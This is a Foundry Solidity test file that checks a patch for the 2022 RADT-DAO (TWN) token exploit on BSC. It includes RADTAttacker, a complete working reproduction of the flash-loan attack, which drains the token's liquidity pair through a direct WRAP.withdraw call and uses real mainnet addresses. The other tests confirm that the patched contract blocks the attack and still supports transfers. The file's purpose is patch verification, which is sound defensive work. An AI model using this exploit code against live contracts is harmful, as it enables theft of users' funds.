// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the RADT-DAO (TWN) exploit, BSC, Sep 2022.
//
// The fix (patch/fix.diff): TWN sets a new `_inWrap` flag around its own
// `_wrap.withdraw(...)` call in transfer()/transferFrom(), and fallback() refuses a
// reward move unless the flag is set. A wrap.withdraw() call made directly by the
// attacker can then no longer move the pair's RADT. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/TWN.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// WRAP stand-in: the real WRAP implementation (0x9122..., unverified, obfuscated) does
// not reproduce against this folder's offline anvil_state.json: its first reflection
// payout goes to address(0) and reverts, so test/RADT_exp.sol fails on the ORIGINAL
// code too (pre-existing). The EVM Playground replaces the WRAP proxy with a shim that
// replays WRAP's observed on-chain payouts (addresses and amounts from output.txt) for
// this exploit's three withdraw() calls. The tests etch the same shim (source copied
// below as WrapShim) over the WRAP proxy, so they run the Playground's exact scenario.
//
// Run offline: _shared/run_poc.sh 2022-09-RADT_exp --match-path test/RADT_patch.sol -vv

interface IWRAP {
    function withdraw(address from, address to, uint256 amount) external;
}

interface IDODO {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface ITWNReward {
    function unsafeTransfer(address from, address to, uint256 amount) external;
}

IERC20 constant USDT_ = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant RADT = IERC20(0xDC8Cb92AA6FC7277E3EC32e3f00ad7b8437AE883);
Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0xaF8fb60f310DCd8E488e4fa10C48907B7abf115e);
IWRAP constant WRAP = IWRAP(0x01112eA0679110cbc0ddeA567b51ec36825aeF9b);
address constant DODO = 0xDa26Dd3c1B917Fbf733226e9e71189ABb4919E3f;
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant HOLDER = 0x68Dbf1c787e3f4C85bF3a0fd1D18418eFb1fb0BE;

/// Copy of the Playground's WRAP shim (crypto-training scripts/poc-configs/synthetic/WrapShim.sol):
/// replays WRAP.withdraw's observed on-chain payouts for the exploit's three withdraw() amounts.
contract WrapShim {
    address constant TWN = 0xDC8Cb92AA6FC7277E3EC32e3f00ad7b8437AE883;
    address constant HOLDER_1 = 0xf8041b0E56a99f647C040dA6C83ff28330673B4D;
    address constant HOLDER_2 = 0x8e1DBE98c35909877004cBB381360d77A6784591;
    address constant HOLDER_3 = 0x410A6aC91D7B7f6b34444276d43A48D850B6786D;
    address constant HOLDER_4 = 0x727F993bf1e276683A997034823fEd3aDd2a3CED;
    address constant HOLDER_5 = 0xC42Fc51d58F66A56C03468b6e0691FBD0918eA6E;

    function withdraw(address from, address to, uint256 amount) external {
        if (amount == 85313419073296524387) {
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_1, 853134190732965243);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_2, 5971939335130756706);
        } else if (amount == 89759384351685062388033) {
            ITWNReward(TWN).unsafeTransfer(to, from, 893287130123185954420);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_3, 897593843516850623880);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_4, 448796921758425311940);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_5, 224398460879212655970);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_1, 897593843516850623880);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_2, 4712367678463465775371);
        } else if (amount == 78488345547432802438) {
            ITWNReward(TWN).unsafeTransfer(to, from, 784883455474328024);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_1, 784883455474328024);
            ITWNReward(TWN).unsafeTransfer(to, HOLDER_2, 5494184188320296169);
        }
    }
}

/// The attack from test/RADT_exp.sol, moved into its own contract so it can run against both versions.
contract RADTAttacker {
    function run() external {
        USDT_.approve(address(ROUTER), type(uint256).max);
        RADT.approve(address(ROUTER), type(uint256).max);
        IDODO(DODO).flashLoan(0, 200_000 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        buyRADT();
        USDT_.transfer(address(PAIR), 1);
        uint256 amount = RADT.balanceOf(address(PAIR)) * 100 / 9;
        WRAP.withdraw(HOLDER, address(PAIR), amount);
        PAIR.sync();
        sellRADT();
        USDT_.transfer(DODO, 200_000 * 1e18);
    }

    function buyRADT() public {
        address[] memory path = new address[](2);
        path[0] = address(USDT_);
        path[1] = address(RADT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1000 * 1e18, 0, path, address(this), block.timestamp);
    }

    function sellRADT() public {
        address[] memory path = new address[](2);
        path[0] = address(RADT);
        path[1] = address(USDT_);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            RADT.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract RADTPatchTest is Test {
    address constant TWN = 0xDC8Cb92AA6FC7277E3EC32e3f00ad7b8437AE883;
    string constant PATCHED_RUNTIME = "patch/runtime/0xdc8cb92aa6fc7277e3ec32e3f00ad7b8437ae883.hex";
    address constant HOLDER_1 = 0xf8041b0E56a99f647C040dA6C83ff28330673B4D;
    address constant HOLDER_2 = 0x8e1DBE98c35909877004cBB381360d77A6784591;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_572_418);
        // Same WRAP stand-in as the Playground (see the header comment).
        vm.etch(address(WRAP), address(new WrapShim()).code);
        vm.label(TWN, "TWN");
        vm.label(address(PAIR), "RADT/USDT pair");
        vm.label(address(WRAP), "WRAP");
    }

    function _applyPatch() internal {
        vm.etch(TWN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets the direct wrap.withdraw drain the pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = USDT_.balanceOf(address(PAIR));
        RADTAttacker attacker = new RADTAttacker();
        attacker.run();
        uint256 profit = USDT_.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT_.balanceOf(address(PAIR)), 18);
        assertEq(profit, 89_012_349_392_513_312_896_021, "the original attack nets ~89,012.35 USDT");
    }

    /// The same attack against the patched token: the reward move it forces is refused.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT_.balanceOf(address(PAIR));
        uint256 pairRadtBefore = RADT.balanceOf(address(PAIR));
        uint256 dodoUsdtBefore = USDT_.balanceOf(DODO);

        RADTAttacker attacker = new RADTAttacker();
        vm.expectRevert(bytes("TWN: reward move outside a transfer"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDT", USDT_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT", USDT_.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair RADT", RADT.balanceOf(address(PAIR)), 18);
        assertEq(USDT_.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(USDT_.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(RADT.balanceOf(address(PAIR)), pairRadtBefore, "pair keeps its RADT");
        assertEq(USDT_.balanceOf(DODO), dodoUsdtBefore, "flash-loan pool unchanged");
    }

    /// Even outside the flash loan, a direct wrap.withdraw on the pair cannot move its RADT.
    function test_patched_directWithdrawOnPairReverts() public {
        _applyPatch();
        uint256 pairRadtBefore = RADT.balanceOf(address(PAIR));
        address attacker = makeAddr("attacker");
        vm.prank(attacker);
        vm.expectRevert(bytes("TWN: reward move outside a transfer"));
        WRAP.withdraw(HOLDER, address(PAIR), 89_759_384_351_685_062_388_033);
        assertEq(RADT.balanceOf(address(PAIR)), pairRadtBefore, "pair keeps its RADT");
    }

    /// The patch keeps WRAP's reward moves working inside a real transfer: buying through
    /// the router pays the same reflection fee to the same holders as on the original code.
    function test_patched_buyStillPaysReflections() public {
        _applyPatch();
        address buyer = address(new RADTAttacker()); // reuse its buyRADT() helper
        deal(address(USDT_), buyer, 1000 * 1e18);
        vm.prank(buyer);
        USDT_.approve(address(ROUTER), type(uint256).max);
        uint256 h1Before = RADT.balanceOf(HOLDER_1);
        uint256 h2Before = RADT.balanceOf(HOLDER_2);

        RADTAttacker(buyer).buyRADT();

        emit log_named_decimal_uint("patched: buyer RADT", RADT.balanceOf(buyer), 18);
        // 85.313... RADT out of the pair, minus the two reflection moves WRAP makes.
        assertEq(RADT.balanceOf(buyer), 85_313_419_073_296_524_387 - 853_134_190_732_965_243 - 5_971_939_335_130_756_706);
        assertEq(RADT.balanceOf(HOLDER_1) - h1Before, 853_134_190_732_965_243, "holder 1 reflection paid");
        assertEq(RADT.balanceOf(HOLDER_2) - h2Before, 5_971_939_335_130_756_706, "holder 2 reflection paid");
    }

    /// transfer/transferFrom still move balances, and the reward window closes when they return.
    function test_patched_transferAndTransferFromStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 holderBal = RADT.balanceOf(HOLDER);
        assertGt(holderBal, 2e18);

        vm.prank(HOLDER);
        assertTrue(RADT.transfer(alice, 1e18));
        assertEq(RADT.balanceOf(alice), 1e18);
        assertEq(RADT.balanceOf(HOLDER), holderBal - 1e18);

        vm.prank(alice);
        RADT.approve(bob, 0.4e18);
        vm.prank(bob);
        assertTrue(RADT.transferFrom(alice, bob, 0.4e18));
        assertEq(RADT.balanceOf(bob), 0.4e18);
        assertEq(RADT.balanceOf(alice), 0.6e18);
        assertEq(RADT.allowance(alice, bob), 0);

        // After the transfers returned, WRAP can no longer move balances on its own.
        vm.prank(address(WRAP));
        (bool ok,) = TWN.call(abi.encodeWithSelector(ITWNReward.unsafeTransfer.selector, alice, bob, 0.1e18));
        assertFalse(ok, "reward move outside a transfer is refused");
        assertEq(RADT.balanceOf(alice), 0.6e18);
    }
}
